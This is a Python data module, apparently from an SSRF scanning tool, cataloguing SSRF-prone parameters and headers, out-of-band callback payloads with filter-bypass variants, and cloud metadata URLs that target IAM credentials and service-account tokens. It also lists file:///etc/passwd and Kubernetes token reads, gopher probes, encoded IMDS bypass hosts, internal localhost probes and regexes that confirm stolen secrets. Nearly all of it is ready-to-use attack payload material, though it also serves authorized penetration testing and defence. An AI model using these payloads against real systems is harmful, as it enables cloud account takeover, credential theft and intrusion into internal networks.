"""SSRF knowledge base — where SSRF hides + how to trigger/bypass/confirm.

Compiled from PortSwigger SSRF labs, HackerOne SSRF disclosures, PayloadsAllThe
Things, and jhaddix/SSRF write-ups.
"""
from __future__ import annotations

# ── Parameters that commonly take a URL / host (SSRF-prone) ──────────────────
SSRF_PARAMS = [
    "url", "uri", "u", "link", "src", "source", "dest", "destination", "redirect",
    "redirect_uri", "redirect_url", "redirecturl", "return", "returnurl", "return_url",
    "next", "continue", "data", "reference", "ref", "site", "html", "feed", "host",
    "port", "to", "out", "view", "dir", "show", "navigation", "open", "file",
    "document", "folder", "root", "path", "pg", "style", "pdf", "template",
    "php_path", "doc", "img", "image", "imageurl", "image_url", "load", "page",
    "callback", "webhook", "webhook_url", "proxy", "fetch", "fetchurl", "domain",
    "forward", "req", "request", "target", "remote", "service", "api", "upload",
    "download", "avatar", "media", "resource", "endpoint", "gateway", "connect",
    "preview", "thumbnail", "screenshot", "import", "importurl", "rss", "xml",
    "wsdl", "callbackurl", "notify", "notifyurl", "sitemap", "check", "validate",
]

# ── Request headers that get proxied / logged / fetched ──────────────────────
SSRF_HEADERS = [
    "Referer", "X-Forwarded-For", "X-Forwarded-Host", "X-Forwarded-Server",
    "X-Real-IP", "X-Client-IP", "X-Originating-IP", "X-Host", "Forwarded",
    "True-Client-IP", "CF-Connecting-IP", "Client-IP", "X-Original-URL",
    "X-Rewrite-URL", "X-Custom-IP-Authorization", "X-WAP-Profile", "Profile",
    "Destination", "From", "X-ProxyUser-Ip", "Contact", "X-Forwarded-Proto",
]

# ── OOB payload templates ({OOB} = marker.collab, {HOST}/{PATH} = target parts) ─
# Each triggers a fetch to our collaborator; bypass forms defeat common filters.
def oob_payloads(oob_host: str, target_host: str = "") -> list[tuple[str, str]]:
    """Return (label, payload) pairs that should all call back to oob_host."""
    p = [
        ("plain-http",     f"http://{oob_host}/"),
        ("plain-https",    f"https://{oob_host}/"),
        ("scheme-less",    f"//{oob_host}/"),
        ("with-port80",    f"http://{oob_host}:80/"),
        ("userinfo-@",     f"http://{target_host}@{oob_host}/"),
        ("fragment-#@",    f"http://{oob_host}#@{target_host}/"),
        ("fragment-#",     f"http://{oob_host}#{target_host}"),
        ("subdomain",      f"http://{oob_host}.{target_host}/" if target_host else f"http://{oob_host}/"),
        ("target-sub",     f"http://{target_host}.{oob_host}/" if target_host else f"http://{oob_host}/"),
        ("backslash",      f"http://{oob_host}\\@{target_host}/"),
        ("double-encode",  f"http:%2f%2f{oob_host}%2f"),
        ("case-proto",     f"HtTp://{oob_host}/"),
        ("whitespace",     f"http://{oob_host}%09/"),
    ]
    return p


# ── Cloud metadata endpoints (RESPONSE-based; the chain to cloud takeover) ───
# (label, url, {header_name: value} required)
CLOUD_METADATA = [
    ("aws-imdsv1-meta",  "http://169.254.169.254/latest/meta-data/", {}),
    ("aws-imds-iam",     "http://169.254.169.254/latest/meta-data/iam/security-credentials/", {}),
    ("aws-imds-userdata","http://169.254.169.254/latest/user-data/", {}),
    ("gcp-metadata",     "http://metadata.google.internal/computeMetadata/v1/instance/", {"Metadata-Flavor": "Google"}),
    ("gcp-sa-token",     "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token", {"Metadata-Flavor": "Google"}),
    ("azure-imds",       "http://169.254.169.254/metadata/instance?api-version=2021-02-01", {"Metadata": "true"}),
    ("azure-token",      "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/", {"Metadata": "true"}),
    ("alibaba-meta",     "http://100.100.100.200/latest/meta-data/", {}),
    ("do-metadata",      "http://169.254.169.254/metadata/v1.json", {}),
    ("oracle-meta",      "http://192.0.0.192/latest/meta-data/", {}),
    ("k8s-sa",           "file:///var/run/secrets/kubernetes.io/serviceaccount/token", {}),
    ("file-passwd",      "file:///etc/passwd", {}),
    ("gopher-probe",     "gopher://169.254.169.254:80/_GET", {}),
]

# IMDS-reach bypasses (when 169.254.169.254 is filtered) — response-based
IMDS_BYPASS_HOSTS = [
    "169.254.169.254", "[::ffff:169.254.169.254]", "2852039166",          # decimal
    "0xa9fea9fe", "0251.0376.0251.0376", "169.254.169.254.nip.io",
    "metadata.google.internal", "[0:0:0:0:0:ffff:a9fe:a9fe]", "①⑥⑨.././",
]

# ── Signatures proving the metadata endpoint responded (response-based SSRF) ──
METADATA_SIGNATURES = [
    r"ami-id", r"instance-id", r"iam/security-credentials", r"AccessKeyId",
    r"SecretAccessKey", r"Token", r"computeMetadata", r"service-accounts",
    r'"access_token"', r"ManagedIdentity", r"subscriptionId", r"droplet_id",
    r"root:.*:0:0:", r"meta-data",
]

# Internal-target payloads to try in a URL param (response/time based)
INTERNAL_PROBES = [
    "http://127.0.0.1/", "http://localhost/", "http://127.0.0.1:22/",
    "http://127.0.0.1:6379/", "http://127.0.0.1:8080/", "http://0.0.0.0/",
    "http://[::1]/", "http://127.1/", "http://2130706433/",
]
